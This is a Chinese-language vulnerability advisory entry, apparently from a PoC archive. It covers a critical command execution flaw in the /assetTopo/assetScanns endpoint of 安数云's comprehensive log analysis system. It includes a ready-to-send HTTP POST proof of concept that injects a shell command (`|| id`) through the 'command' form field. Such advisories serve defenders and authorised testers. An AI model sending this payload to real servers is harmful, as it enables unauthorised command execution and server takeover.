---
title: 安数云综合日志分析系统 /assetTopo/assetScanns 命令执行漏洞
cve: ''
severity: 严重
type: 命令执行,HW-2023,HW-2025
vendor: ''
product: 安数云综合日志分析系统
published: '2025-07-17'
poc: Public
language: http
source: https://gobysec.net/updates#AnShuYu
biupoc_url: https://poc.biu.life/ti/-iSAg1HQFchVXP9U0pgD0FZ9C7D2A9eBggodO7XmkRNA_moGjV3HVpZQ8FTkj8Q4qXeii3uE2Zj8JsxrRQy5gE7i9uCjnxaIKlRfEgBh-mn_eBg1Y0Fha0YOE2TqsKj33uwrKg
references:
- https://mrxn.net/jswz/datacloudsec-assetTopo-assetScanns-rce.html
- https://cn-sec.com/archives/4627747.html
- https://nosec.org/m/share/5898.html
---

# 安数云综合日志分析系统 /assetTopo/assetScanns 命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-iSAg1HQFchVXP9U0pgD0FZ9C7D2A9eBggodO7XmkRNA_moGjV3HVpZQ8FTkj8Q4qXeii3uE2Zj8JsxrRQy5gE7i9uCjnxaIKlRfEgBh-mn_eBg1Y0Fha0YOE2TqsKj33uwrKg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：命令执行,HW-2023,HW-2025
- **影响产品**：安数云综合日志分析系统
- **收录日期**：2025-07-17
- **PoC 状态**：Public

## 描述

安数云日志审计系统是安数云公司自主研发的专业日志安全审计产品。该系统可以实时监视网络中的各种操作行为和攻击信息，通过事件监控模块监控网络设备、主机系统等的日志信息，及时发现正在发生和已经发生的安全事件，并通过响应模块采取措施，确保网络和业务系统的安全。安数云综合日志分析系统的 /assetTopo/assetScanns 接口存在命令执行漏洞，攻击者可以利用该漏洞在服务器端执行任意命令，写入后门，获取服务器权限，进而控制整个web服务器。

## PoC

```http
POST /assetTopo/assetScanns HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 35
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Ubuntu; Linux i686; rv:134.0) Gecko/20100101 Firefox/134.0

command=echo%20vulnerable%20||%20id
```

独立文件：[`pocs/2025/2025_安数云综合日志分析系统-assettopo-assetscanns-命令执行漏洞.http`](../../pocs/2025/2025_安数云综合日志分析系统-assettopo-assetscanns-命令执行漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#AnShuYu
- https://mrxn.net/jswz/datacloudsec-assetTopo-assetScanns-rce.html
- https://cn-sec.com/archives/4627747.html
- https://nosec.org/m/share/5898.html
